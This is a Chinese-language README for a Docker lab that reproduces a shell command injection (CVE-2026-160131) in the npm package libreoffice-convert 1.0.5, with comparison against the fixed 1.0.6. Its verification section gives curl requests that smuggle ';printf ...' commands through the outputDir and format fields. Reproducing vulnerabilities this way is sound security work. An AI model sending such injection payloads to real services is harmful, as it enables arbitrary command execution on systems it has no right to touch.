# @smenikdov/libreoffice-convert 1.0.5 —— CVE-2026-160131 复现环境

最小复现镜像（`role=repro`）：Node.js v22 + Debian bookworm-slim 运行时 + 包自带的 LibreOffice 6.1.0
（`instdir`，已裁剪）+ 未打补丁的 **`@smenikdov/libreoffice-convert@1.0.5`** 与修复版 `1.0.6`。
库的 `convertWordFiles(pathFile, extOutput, outputDir)` 把 `outputDir` 未转义、`extOutput` 仅用未锚定
`/(doc|docx|pdf|odt)$/` 校验后拼进 `child_process.execSync()` 的 shell 命令（`timeout 6s soffice.bin ...
--convert-to ${extOutput} --outdir ${outputDir} '${pathFile}'`），攻击者可经 shell 元字符执行任意命令。

镜像内 `/app/server.js` 是一个最小演示外壳：`POST /convert`（JSON `{"file","format","outputDir"}`）把
参数交给 1.0.5 的 `convertWordFiles()`，`POST /convert-fixed` 交给 1.0.6（对照），另有只读端点
`GET /healthz`、`GET /files`、`GET /read?name=<file>`（读取 `/app/out` 顶层文件）用于观察注入命令的
副作用。详细报告：`REPORT-CVE-2026-160131.md`；扩展检索候选文档：
`docs/CVE-2026-160131-nvd-candidates.md`（本轮检索 `selected=0`，无可复现候选）。

## 镜像与 tar

- 镜像：`libreoffice-convert:1.0.5_night007`
  （digest `sha256:bc029e0d0c2f592a46bdeddbd7a22653ebd88ff3efd7b509a2ea7444d69d017d`，约 477 MiB）
- 外部 tar：交付在交付目录之外的 `/home/wsl/chat/docker_tar/`（交付目录内不放任何 `*.tar`；
  `sha256` / 字节数以 `MANIFEST.json` 的 `tar_sha256` / `tar_bytes` 为准）
- 校验与导入：

```bash
# 在外部 tar 目录里自发现并比对 MANIFEST 的 tar_sha256 / tar_bytes
sha256sum /home/wsl/chat/docker_tar/*libreoffice-convert*_night007.tar
docker load -i /home/wsl/chat/docker_tar/*libreoffice-convert*_night007.tar
docker images | grep libreoffice-convert        # 应见 libreoffice-convert:1.0.5_night007
```

## 镜像瘦身审计摘要

- profile：`repro-rebuild`（允许重建瘦身）
- before_bytes：`1142912118`（1.14 GB，单阶段 `node:22-bookworm-slim` 基线：apt 装运行库、
  `npm install` 两个包、把 117 MB 的 `lo.tar.gz` COPY 进镜像再解包、`chown -R /app` 各占整层）
- after_bytes：`500596095`（约 477 MiB，约 -56%）
- methods：`multi-stage-build`、`debian-slim-runtime-base`、`node-binary-only`、
  `offline-tarball-npm-install`、`apt-no-install-recommends`、`same-layer-cleanup`、
  `trim-libreoffice-unused-components`、`copy-chown-no-extra-layer`、`lo-profile-warmup`
- 瘦身后已在最终镜像（同一 digest `bc029e0d…`）上重跑 `repro-verify.sh`（PASS），
  `slimming.verified_digest` = 镜像 digest；详见 `MANIFEST.json` 的 `image.slimming`

## 启动

```bash
# 固定宿主端口（只绑 127.0.0.1）：
docker run -d --name loc-160131-night007 -p 127.0.0.1:27931:8080 libreoffice-convert:1.0.5_night007
docker port loc-160131-night007

# 或者用随机端口（-P 每次重新分配宿主端口，必须现查）：
docker run -itdP --name loc-160131-night007 libreoffice-convert:1.0.5_night007
docker port loc-160131-night007 8080/tcp
```

- 容器内 `8080` = HTTP 演示服务（`/app/server.js`），进程以 `USER 1000:1000` 运行
- 端点：`GET /`、`GET /healthz`、`GET /files`、`GET /read?name=<file>`、
  `POST /convert`（→ lib 1.0.5）、`POST /convert-fixed`（→ lib 1.0.6）
- 无默认凭据（服务本身没有认证）；不使用 `--privileged` / `--cap-add` / `--device` / `--network host`
- 镜像内布局：`/app/vuln/node_modules/@smenikdov/libreoffice-convert`（1.0.5 + `dist/instdir` LibreOffice）、
  `/app/fixed/node_modules/@smenikdov/libreoffice-convert`（1.0.6，`dist/instdir` 软链到 1.0.5 的副本）、
  `/app/samples/sample.docx`、`/app/out`、`/app/home`（`HOME`）、`/app/server.js`
- **`-P` 会把端口发布到宿主所有接口**：本镜像仅为漏洞复现用途，服务无认证且可被利用执行命令，
  严禁暴露到公网或不可信网络；本地复现请用 `-p 127.0.0.1:<端口>:8080`

## 一键验证

```bash
cd /home/wsl/chat/libreoffice-convert_1.0.5
KIT=/home/wsl/yixuan_skills/vul/kit
P=27931   # 若用随机端口：P=$(docker port loc-160131-night007 8080/tcp | head -1 | sed 's/.*://')

# 1) 服务身份
curl --noproxy '*' -s http://127.0.0.1:$P/healthz
#    -> {"ok":true,"service":"libreoffice-convert-demo","vuln_version":"1.0.5","fixed_version":"1.0.6",...}

# 2) 对照：证明文件不存在；正常转换成功
curl --noproxy '*' -s -o /dev/null -w '%{http_code}\n' "http://127.0.0.1:$P/read?name=pwn-test.txt"   # 404
curl --noproxy '*' -s -X POST -H 'Content-Type: application/json' \
     -d '{"file":"sample.docx","format":"pdf","outputDir":"/app/out"}' http://127.0.0.1:$P/convert
#    -> {"ok":true,"lib_version":"1.0.5","result":"/app/out/sample.pdf"}
curl --noproxy '*' -s http://127.0.0.1:$P/files      # 出现 sample.pdf

# 3) 触发命令注入（outputDir 未转义；分号后的 printf 作为独立 OS 命令执行）
curl --noproxy '*' -s -X POST -H 'Content-Type: application/json' \
     -d '{"file":"sample.docx","format":"pdf","outputDir":"/app/out;printf %s HELLO>/app/out/pwn-test.txt;#"}' \
     http://127.0.0.1:$P/convert
curl --noproxy '*' -s "http://127.0.0.1:$P/read?name=pwn-test.txt"                # content=HELLO

# 4) 触发命令注入（extOutput 弱校验：必须以 doc/docx/pdf/odt 结尾）
curl --noproxy '*' -s -X POST -H 'Content-Type: application/json' \
     -d '{"file":"sample.docx","format":"pdf;printf %s FMT>/app/out/pwnfmt-test.txt;pdf","outputDir":"/app/out"}' \
     http://127.0.0.1:$P/convert                                                 # 500 "Error converting the file"
curl --noproxy '*' -s "http://127.0.0.1:$P/read?name=pwnfmt-test.txt"            # content=FMT

# 5) 修复版对照（1.0.6）：同样载荷不执行
curl --noproxy '*' -s -X POST -H 'Content-Type: application/json' \
     -d '{"file":"sample.docx","format":"pdf;printf %s FIX>/app/out/pwnfix-test.txt;pdf","outputDir":"/app/out"}' \
     http://127.0.0.1:$P/convert-fixed                                          # 500 "Format to be converted not accepted"

# 6) 严格验证（抓包 + nonce 绑定 + 回写 MANIFEST；需要干净容器）
bash "$KIT/scripts/repro-verify.sh" poc/cve-2026-160131.py --target 127.0.0.1:$P \
     --cve CVE-2026-160131 --capture-port $P --project . --update-manifest --timeout 120
```

## 已知现象

- 每次注入请求耗时约 6 秒：注入把 `'${pathFile}'` 注释掉（`#`）或替换成尾部命令，`soffice.bin` 因没有
  输入文件一直等到 `timeout 6s` 才被杀，但 `;` 后面的注入命令仍会执行（`execSync` 的退出码取最后一条
  命令的）。
- `extOutput` 向量里库会抛 `Error converting the file`（HTTP 500）：因为注入字符串末尾的 `pdf --outdir ...`
  找不到命令导致退出码非 0；**注入是否成功要看 `GET /read?name=...` 的内容，不能只看 HTTP 200**。
- PoC 在第一个请求前 `sleep(1.2)`、最后一个请求后再 `sleep(1.0)`：前者避开 `capture-pcap.sh start`
  后 dumpcap 尚未武装好的竞态，后者让最后一次请求/响应落盘再退出（否则抓包尾部会少几帧）。
- 镜像里 `/app/vuln/.../dist/instdir/user` 是预热好的 LibreOffice 用户配置；若删除该目录，全新配置下
  第一次 `soffice.bin` 调用会以 rc=81 退出、第二次起正常。
- 演示服务只允许 `GET /read` 读取 `/app/out` 顶层文件名（`..` 与子目录被拒绝），只允许 `file` 是
  `/app/samples` 下的裸文件名（避免把 `pathFile` 变成注入点）。
- 反复复跑会在容器 `/app/out` 留下 `pwn-*.txt` / `sample.pdf`，重建容器即可恢复干净状态。

## 本环境不展示什么（边界）

- 只证明 **`@smenikdov/libreoffice-convert@1.0.5` 的 `convertWordFiles()` 存在 shell 命令注入**；不证明
  任何具体业务应用会把用户输入传给 `outputDir` / `extOutput`（演示外壳是本镜像自带的，非 npm 包部分）。
- Windows 分支（`convertCommandWindows`）未在 Windows 上实测；`pathFile` 参数的注入未纳入本报告。
- LibreOffice 做了裁剪（去掉 Calc/Impress/Base/图表/非 Writer 的导入过滤器与 UI 配置）：只实测
  docx→pdf 转换；其他格式转换未在裁剪后镜像里测试。
- 扩展检索（NVD/CVE.org）本轮 `found=1, selected=0`（唯一命中是种子自身；`nvd-web` 与 `cveorg`
  源 DNS 不可达，降级为 NVD API `channel=api`），因此本项目只有种子一条 CVE；详见
  `docs/CVE-2026-160131-nvd-candidates.md`。

## 漏洞状态

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160131 | PASS | 141 | evidence/CVE-2026-160131.pcap | poc/cve-2026-160131.py | REPORT-CVE-2026-160131.md | libreoffice-convert 1.0.5 convertWordFiles() OS command injection: POST /convert outputDir='/app/out;printf %s <nonce>>/app/out/pwn-RV-dd3f8c96c1864a060fd67bdd.txt;#' -> HTTP 200 and /read content==nonce; extOutput='pdf;printf %s <nonce>>...;pdf' passed '/(doc\|docx\|pdf\|odt)$/' -> /read content==nonce; controls: safe convert produced sample.pdf and proof 404, fixed 1.0.6 rejected extOutput and created no proof file; nonce=RV-dd3f8c96c1864a060fd67bdd |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
